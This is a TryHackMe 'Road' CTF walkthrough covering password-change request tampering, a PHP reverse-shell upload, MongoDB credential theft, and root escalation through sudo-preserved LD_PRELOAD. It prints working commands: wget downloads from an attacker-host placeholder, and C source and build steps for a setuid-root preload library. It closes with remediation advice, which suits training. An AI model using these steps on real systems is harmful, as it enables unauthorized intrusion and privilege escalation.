# Road — TryHackMe Walkthrough

A walkthrough of the **Road** room on TryHackMe, covering network reconnaissance, web application testing, password-reset workflow manipulation, and an unsafe PHP profile-image upload. By intercepting the password-change request and modifying the email parameter to the administrator address, access to the administrator account is obtained. The profile-image upload then provides a route to upload and execute a PHP reverse shell, resulting in initial access as `www-data`.

After obtaining a shell, local enumeration identifies a MongoDB instance bound to localhost. The database contains credentials for the `webdeveloper` account, which can be used to switch users. Sudo configuration then reveals that `webdeveloper` can run `sky_backup_utility` with `LD_PRELOAD` preserved. A custom shared library with a constructor that changes the process UID/GID to root provides the final privilege escalation.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, callback addresses, credentials, and flags are lab-specific. Recovered credentials and flags are intentionally not reproduced in this public write-up.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Road |
| Difficulty | Not stated in the supplied report |
| Operating System | Ubuntu 20.04 LTS (as shown in the SSH session) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80) |
| Web Server | Apache 2.4.41 (Ubuntu) |
| Initial Weakness | Password-reset request manipulation and unsafe profile-image upload |
| Initial Access | PHP reverse shell through profile image upload |
| Initial User | `www-data` |
| Credential Discovery | Local MongoDB database |
| User Access | `webdeveloper` |
| Privilege Escalation | Sudo `LD_PRELOAD` environment variable abuse |
| Privileged Program | `sky_backup_utility` |
| Final Access | Root |

## Scope

The assessment covers the externally exposed SSH and HTTP services, the Sky Couriers web application, its administrator profile and password-change functionality, the profile-image upload endpoint, and local privilege escalation from the web-server account. Post-exploitation enumeration includes the local MongoDB service on TCP port `27017`, credential discovery for `webdeveloper`, and sudo policy review for `sky_backup_utility`.

## Objectives

- Enumerate exposed services and identify the web server.
- Discover the application's public paths using Gobuster.
- Review the administrator profile and password-change workflow.
- Intercept the password-change request with Burp Suite and modify the email parameter to the administrator address.
- Inspect the profile page source to identify where uploaded profile images are stored.
- Validate that a PHP file can be uploaded through the profile-image functionality.
- Obtain an initial reverse shell as `www-data`.
- Upgrade the shell to a more interactive Bash session.
- Retrieve the user flag from the `webdeveloper` home directory.
- Transfer and execute LinPEAS.
- Identify the local MongoDB service and enumerate its databases and collections.
- Recover the `webdeveloper` credentials from the MongoDB data.
- Switch to `webdeveloper` and inspect sudo permissions.
- Abuse the preserved `LD_PRELOAD` environment variable when executing `sky_backup_utility`.
- Obtain root access and retrieve `/root/root.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `Burp Suite` · `HTTP Request Manipulation` · `Password Reset Testing` · `File Upload Testing` · `PHP` · `Netcat` · `Bash` · `LinPEAS` · `MongoDB` · `Mongo Shell` · `SSH` · `sudo` · `LD_PRELOAD` · `GCC` · `Linux Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster web enumeration
        |
        v
Review administrator profile and password-change workflow
        |
        v
Intercept request with Burp Suite
        |
        v
Change email parameter to admin@sky.thm
        |
        v
Administrator account access
        |
        v
Inspect profile image upload and upload directory
        |
        v
Upload PHP reverse shell
        |
        v
Initial shell as www-data
        |
        v
Upgrade shell and retrieve user.txt
        |
        v
LinPEAS / local service enumeration
        |
        v
Discover MongoDB on 127.0.0.1:27017
        |
        v
Enumerate database and find webdeveloper credentials
        |
        v
Switch to webdeveloper
        |
        v
sudo -l reveals sky_backup_utility and preserved LD_PRELOAD
        |
        v
Compile malicious shared library
        |
        v
sudo LD_PRELOAD=... sky_backup_utility
        |
        v
Root shell and /root/root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies SSH on port `22` and HTTP on port `80`. The web service is Apache `2.4.41` on Ubuntu, and the SSH service is OpenSSH `8.2p1`.

![Road walkthrough evidence 01](assets/road-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web application with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

Use the discovered paths to map the application's accessible pages and locate the profile and account-management functionality.

![Road walkthrough evidence 02](assets/road-stage-02.png)

### 3. Initial Access — Inspect the Administrator Profile

The report finds an administrator profile page with an option to upload a profile image. The profile information exposes the email address associated with the administrator account, which is later used when testing the password-change workflow.

![Road walkthrough evidence 03](assets/road-stage-03.png)

### 4. Review the Password-Change Form

Open the password-change page and inspect the form fields and request behavior. The report uses Burp Suite to capture the HTTP request generated when submitting the form.

![Road walkthrough evidence 04](assets/road-stage-04.png)

### 5. Modify the Password-Change Request with Burp Suite

Intercept the password-change request in Burp Suite and review its parameters. The report changes the email address in the request to the administrator address:

```text
admin@sky.thm
```

This demonstrates an authorization flaw in the account-management workflow: the server accepts a client-supplied email identity without adequately verifying that the requester is authorized to modify that account.

Only perform this request manipulation against the assigned lab target.

![Road walkthrough evidence 05](assets/road-stage-05.png)

### 6. Identify the Profile-Image Upload Location

Inspect the profile page source. The report identifies the directory used to store uploaded profile images. Knowing the upload location helps determine whether the uploaded content can be reached and executed by the web server.

![Road walkthrough evidence 06](assets/road-stage-06.png)

### 7. Validate PHP Upload Handling

The report captures the profile-image upload request in Burp Suite and demonstrates that a PHP file can be uploaded through the functionality. This indicates that file type validation is insufficient and that executable server-side content is not adequately blocked.

![Road walkthrough evidence 07](assets/road-stage-07.png)

### 8. Start a Netcat Listener

Prepare the reverse-shell payload with the attacker's reachable TryHackMe VPN address and chosen callback port. Start a listener before triggering the uploaded file:

```bash
nc -nvlp 1234
```

![Road walkthrough evidence 08](assets/road-stage-08.png)

### 9. Trigger the Reverse Shell

Access the uploaded PHP file through the discovered profile-image path to trigger execution. When the callback arrives, verify the shell context:

```bash
whoami
id
```

The report confirms an initial shell as `www-data`.

![Road walkthrough evidence 09](assets/road-stage-09.png)

### 10. Retrieve the User Flag

Enumerate the home directories and locate the `webdeveloper` account's home directory:

```bash
cd /home
ls -la
cd /home/webdeveloper
ls -la
cat user.txt
```

The report shows the user flag being read from the `webdeveloper` home directory. The flag itself is omitted from this public write-up.

![Road walkthrough evidence 10](assets/road-stage-10.png)

### 11. Upgrade the Shell to Bash

The initial reverse shell is limited. The report attempts to spawn a Bash shell using Python, but Python is unavailable in the initial context. It then uses the available Bash executable to improve the shell:

```bash
SHELL=/bin/bash script -q /dev/null
```

This provides a more usable interactive shell for subsequent enumeration.

![Road walkthrough evidence 11](assets/road-stage-11.png)

### 12. Transfer and Run LinPEAS

The report hosts `linpeas.sh` on the attacking machine and downloads it to the target using `wget`. For example, start a temporary HTTP server in the directory containing the script:

```bash
python3 -m http.server 8000
```

From the target:

```bash
cd /tmp
wget http://<ATTACKER_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

![Road walkthrough evidence 12](assets/road-stage-12.png)

### 13. Identify the Local MongoDB Service

The local enumeration identifies a MongoDB instance. The configuration evidence shows that MongoDB is listening on the loopback interface at port `27017`, so it is not directly exposed as a remote service.

The report also shows the MongoDB data directory and log configuration. This is an important lead because local processes may be able to query the database even though it is not externally reachable.

![Road walkthrough evidence 13](assets/road-stage-13.png)

### 14. Enumerate MongoDB Databases

Connect to the local MongoDB instance using the available MongoDB shell:

```bash
mongo
```

List the available databases:

```javascript
show dbs
```

The report proceeds into the `backup` database and inspects its collections.

![Road walkthrough evidence 14](assets/road-stage-14.png)

### 15. Find the `webdeveloper` Credentials

Select the relevant database and enumerate its collections:

```javascript
use backup
show collections
```

Inspect the stored records:

```javascript
db.user.find()
```

The report finds user records containing account information, including credentials associated with `webdeveloper`. These credentials are used for the next stage. Do not reproduce the recovered password in the repository.

![Road walkthrough evidence 15](assets/road-stage-15.png)

### 16. Switch to `webdeveloper` and Inspect Sudo Permissions

Use the recovered database credential to switch to the `webdeveloper` account:

```bash
su webdeveloper
```

Then inspect the sudo policy:

```bash
sudo -l
```

The report shows that `webdeveloper` can run the `sky_backup_utility` program with elevated privileges. It also shows that the `LD_PRELOAD` environment variable is preserved through sudo. This combination is the key to the final privilege escalation.

![Road walkthrough evidence 16](assets/road-stage-16.png)

### 17. Prepare the Shared-Library Payload

Create a C source file on the attacking machine. The report's payload uses a shared-library constructor to change the process group and user IDs to root and then launch Bash:

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Save the source as `root_shell.c`.

![Road walkthrough evidence 17](assets/road-stage-17.png)

### 18. Compile the Shared Library

Compile the C source as a shared object suitable for use with `LD_PRELOAD`:

```bash
gcc -fPIC -shared -o root_shell.so root_shell.c -nostartfiles
```

The report shows the compilation output and the resulting `root_shell.so` file. If the compiler reports warnings, verify that the shared object was generated successfully before transferring it.

![Road walkthrough evidence 18](assets/road-stage-18.png)

### 19. Transfer the Shared Library to the Target

Start a temporary HTTP server on the attacking machine in the directory containing `root_shell.so`:

```bash
python3 -m http.server 8000
```

From the target, download the shared object into the `webdeveloper` home directory:

```bash
cd /home/webdeveloper
wget http://<ATTACKER_IP>:8000/root_shell.so
```

![Road walkthrough evidence 19](assets/road-stage-19.png)

### 20. Execute `sky_backup_utility` with `LD_PRELOAD`

Use the preserved environment variable to preload the shared object while invoking the sudo-authorized backup utility:

```bash
sudo LD_PRELOAD=/home/webdeveloper/root_shell.so sky_backup_utility
```

The shared-library constructor executes in the privileged process context and spawns Bash with root privileges. Verify the resulting identity and retrieve the root flag:

```bash
whoami
id
cat /root/root.txt
```

The final screenshot confirms root access and shows the root flag being read.

![Road walkthrough evidence 20](assets/road-stage-20.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Password-change request accepts a client-controlled email identity | High | Enables unauthorized modification of another account if server-side ownership checks are missing |
| Profile-image upload accepts PHP content | Critical | Enables server-side code execution and initial access as the web-server account |
| MongoDB data accessible to the compromised local context | High | Exposes application records and credentials for another local account |
| Credentials stored in MongoDB allow access as `webdeveloper` | High | Enables a privilege transition to a local user account |
| Sudo preserves `LD_PRELOAD` for a privileged utility | Critical | Allows an attacker-controlled shared library to execute in a privileged process |
| `sky_backup_utility` can be invoked with elevated privileges | High | Provides the execution context used for the `LD_PRELOAD` escalation |

## Remediation Recommendations

- Bind password-reset and password-change operations to the authenticated account on the server. Never trust a client-supplied email address as the sole account selector.
- Require current-password verification or a secure, single-use reset token for sensitive account changes.
- Apply authorization checks to every profile and account-management endpoint.
- Validate uploaded files by content and allowlist only safe image formats. Do not rely solely on filename extensions or client-provided MIME types.
- Store uploads outside the web root and disable PHP/script execution in upload directories.
- Run the web application with a dedicated low-privilege account and restrict filesystem access.
- Protect MongoDB with authentication and least-privilege database roles. Avoid storing plaintext passwords; use strong password hashing for account credentials.
- Bind MongoDB to localhost when remote access is unnecessary, while still enforcing authentication and access controls.
- Review sudoers rules and remove `LD_PRELOAD` from preserved environment variables for privileged commands.
- Avoid allowing unprivileged users to run general-purpose or insufficiently constrained utilities as root.
- Ensure privileged utilities and their dependencies are root-owned and not writable by unprivileged users.
- Monitor changes to sudo configuration, unexpected shared-library loading, and suspicious child processes spawned by privileged utilities.

## References

- [TryHackMe — Road](https://tryhackme.com/room/road)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [MongoDB Documentation](https://www.mongodb.com/docs/)
- [Linux `ld.so` / Dynamic Linker](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [GCC Documentation](https://gcc.gnu.org/onlinedocs/)

---

*All 20 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap, Gobuster, administrator profile, password-change form, Burp request manipulation, profile upload path in source, PHP upload request/response, Netcat listener, initial reverse shell, user flag, shell upgrade, LinPEAS transfer, MongoDB configuration, MongoDB shell/database enumeration, credential discovery, sudo permissions, C payload source, compilation, shared-object transfer, and final root execution. Commands are copyable; target and callback addresses use placeholders, and recovered credentials and flags are omitted.*
